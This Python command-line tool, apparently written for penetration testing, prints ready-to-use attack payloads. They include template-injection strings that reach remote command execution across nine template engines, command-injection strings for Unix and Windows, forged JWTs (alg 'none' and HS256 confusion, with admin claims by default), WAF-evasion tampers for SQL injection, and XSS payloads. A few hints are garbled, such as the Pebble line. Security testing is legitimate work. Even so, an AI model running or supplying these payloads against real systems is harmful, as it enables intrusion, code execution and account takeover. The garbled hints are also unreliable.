#!/usr/bin/env python3
"""payloadcraft — context-aware payload generator for security testing.

Subcommands produce request-ready payloads for common injection contexts,
fingerprint template engines from probe responses, and forge JWT test tokens.
Every subcommand prints payloads plus the evidence-check to run them against.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import urllib.parse

VERSION = "0.1.0"
AUTHOR = "0xzyd"


# ---------------------------------------------------------------- ssti ----
# engine -> probe -> expected computed output (distinguishing probes first)
ENGINE_PROBES = {
    "Jinja2":     {"{{7*'7'}}": "7777", "{{7*7}}": "49"},
    "Twig":       {"{{7*'7'}}": "49",   "{{7*7}}": "49"},
    "JSP EL":     {"${7*7}": "49", "#{7*7}": "49"},
    "ERB":        {"<%= 7*7 %>": "49"},
    "Velocity":   {"#set($x=7*7)${x}": "49"},
    "Freemarker": {"${7*7}": "49"},
    "Mako":       {"${7*7}": "49"},
    "Smarty":     {"{7*7}": "49"},
    "Pebble":     {"{{7*7}}": "49"},
}

def cmd_ssti(args):
    body = args.response
    sent = args.sent
    print(f"[*] Matching response against engines (probe sent: {sent or 'any'})")
    matches = []
    for name, probes in ENGINE_PROBES.items():
        for probe, expect in probes.items():
            if sent and probe != sent:
                continue
            if expect in body:
                matches.append((name, probe, expect))
    if not matches:
        print("  [-] no engine matched; check for encoded output or WAF rewriting")
        sys.exit(1)
    for name, probe, expect in matches:
        print(f"  [+] {name}: probe {probe!r} output {expect!r} found")
    print("[!] Distinguishing test if several match: send {{7*'7'}} — 7777 = Jinja2, 49 = Twig. "
          "A static echo does NOT prove execution (negative control: {{8*7}} must show 56).")
    rce = {
        "Jinja2": "{{ ''.__class__.__mro__[1].__subclasses__() }}  -> locate subprocess.Popen subclass, then: {{ c('id',shell=True,stdout=-1).communicate()[0] }}",
        "Twig":   "{{ ['id']|map('system')|join }}  or {{ ['id']|filter('system') }}",
        "JSP EL": "#{Runtime.getRuntime().exec('id')} via Spring SpEL: T(java.lang.Runtime).getRuntime().exec('id')",
        "ERB":    "<%= `id` %> or <%= IO.popen('id').read %>",
        "Velocity": "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$rt.getRuntime().exec('id'))",
        "Freemarker": "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
        "Mako":   "${__import__('os').popen('id').read()}",
        "Smarty": "{Smarty_Internal_Write_File::writeFile($x,'<?php system(\"id\"); ?>',self::instance())}",
        "Pebble": "{% set x = 'id' %} via peeking: {{ class.forName('java.lang.Runtime') }}",
    }
    for engine, payload in rce.items():
        print(f"  [i] {engine} RCE hint: {payload}")


# ---------------------------------------------------------------- cmdi ----
CMDI_CONTEXTS = {
    "unix-plain":   ["; id", "$(id)", "`id`", "%0aid", "| id", "&& id"],
    "unix-quote":   ["'; id #", '" && id "', "'$(id)'", "\";id;\""],
    "windows":      ["& whoami", "| whoami", "&& whoami", "%0a whoami"],
    "json":         ["; id", "$(id) unicode-escaped as \\u0024\\u0028\\u0069\\u0064\\u0029"],
    "oob":          ["unique-subdomain-per-parameter, e.g. <param>.<token>.oast.example; "
                     "re-run DNS after 60s (cache fakes success)"],
}

def cmd_cmdi(args):
    print(f"[*] Command-injection payloads for context: {args.context}")
    for p in CMDI_CONTEXTS[args.context]:
        enc = urllib.parse.quote(p, safe="")
        print(f"  [>] {p}")
        if args.url_encode:
            print(f"      url-encoded: {enc}")
    print("[!] Baseline the endpoint latency first (blind sleep payloads need a no-payload "
          "baseline measured 3x); one unique OOB subdomain per parameter for attribution.")

# ---------------------------------------------------------------- jwt -----
def _b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def cmd_jwt(args):
    header = {"alg": args.alg, "typ": "JWT"}
    if args.kid:
        header["kid"] = args.kid
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(args.claims, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    if args.alg == "none":
        sig = ""
        token = f"{h}.{p}."
    elif args.alg in ("HS256", "HS512"):
        alg = hashlib.sha256 if args.alg == "HS256" else hashlib.sha512
        sig = _b64(hmac.new(args.secret.encode(), signing_input, alg).digest())
        token = f"{h}.{p}.{sig}"
    else:
        print(f"  [-] alg {args.alg} needs a real key; only none/HS forged here")
        sys.exit(1)
    print(f"  [>] alg={args.alg}")
    print(f"  [>] token: {token}")
    if args.alg == "none":
        print("[!] Verify: send to a privileged endpoint with the tampered claims; "
              "a 401 with alg-none means the server validates properly (REJECT).")
    else:
        print("[!] RS256->HS256 confusion: secret = the server's PUBLIC key bytes (PEM, "
              "no headers optional — try both). If accepted, the server signs checks are broken.")

# ---------------------------------------------------------------- sqli ----
SQLI_TAMPERS = {
    "space2comment": (" ", "/**/"),
    "space2hash":    (" ", "%23%0a"),
    "space2plus":    (" ", "+"),
    "like-eq":       ("=", " LIKE "),
    "noteq":         ("!=", "<>"),
    "mid-substr":    ("substring", "mid"),
}

def cmd_sqli(args):
    payload = args.payload
    print(f"[*] Tamper variants of: {payload!r}")
    n = 0
    for name, (a, b) in SQLI_TAMPERS.items():
        if a in payload:
            print(f"  [{name}] {payload.replace(a, b)}")
            n += 1
    if not n:
        print("  [-] no known tamper target found in payload (spaces / = / != / substring)")
    print("[!] Pick ONE tamper based on observed filter behavior (403 page = WAF, 500 = app "
          "filter); never spray the whole list — noise triggers IP bans mid-run.")

# ---------------------------------------------------------------- xss -----
XSS_CONTEXTS = {
    "html-body":  '<img src=x onerror=alert(1)>',
    "attr":       '" autofocus onfocus=alert(1) x="',
    "script":     '</script><script>alert(1)</script>',
    "href":       'javascript:alert(1)',
    "css":        '</style><script>alert(1)</script>',
    "textarea":   '</textarea><script>alert(1)</script>',
    "clobber":    '<a id=config></a><a id=config name=debug href=javascript:alert(1)>',
}

def cmd_xss(args):
    print(f"[*] XSS payloads for context: {args.context}")
    for name, p in (XSS_CONTEXTS.items() if args.context == "all" else [(args.context, XSS_CONTEXTS[args.context])]):
        print(f"  [{name}] {p}")
    print("[!] Payload presence in HTML is NOT execution — confirm the sink fires in a real "
          "browser and capture console/Network evidence.")

# ---------------------------------------------------------------- main ----
def main():
    ap = argparse.ArgumentParser(prog="payloadcraft", description=__doc__)
    ap.add_argument("--version", action="version", version=f"%(prog)s {VERSION} by {AUTHOR}")
    sub = ap.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("ssti", help="fingerprint template engine from a probe response")
    s.add_argument("--response", required=True, help="response body text (or path via @file)")
    s.add_argument("--sent", default=None, help="the exact probe you sent, to filter matches")
    s.set_defaults(fn=cmd_ssti)

    s = sub.add_parser("cmdi", help="command-injection payloads per context")
    s.add_argument("--context", choices=list(CMDI_CONTEXTS), default="unix-plain")
    s.add_argument("--url-encode", action="store_true")
    s.set_defaults(fn=cmd_cmdi)

    s = sub.add_parser("jwt", help="forge test JWT (none / HS confusion)")
    s.add_argument("--alg", choices=["none", "HS256", "HS512"], default="none")
    s.add_argument("--claims", type=json.loads, default={"role": "admin", "user_id": "1"})
    s.add_argument("--secret", default="")
    s.add_argument("--kid", default=None)
    s.set_defaults(fn=cmd_jwt)

    s = sub.add_parser("sqli", help="WAF tamper variants for a SQLi payload")
    s.add_argument("--payload", required=True)
    s.set_defaults(fn=cmd_sqli)

    s = sub.add_parser("xss", help="context-specific XSS payloads")
    s.add_argument("--context", choices=list(XSS_CONTEXTS) + ["all"], default="all")
    s.set_defaults(fn=cmd_xss)

    args = ap.parse_args()
    if getattr(args, "response", "").startswith("@"):
        with open(args.response[1:]) as f:
            args.response = f.read()
    args.fn(args)


if __name__ == "__main__":
    main()
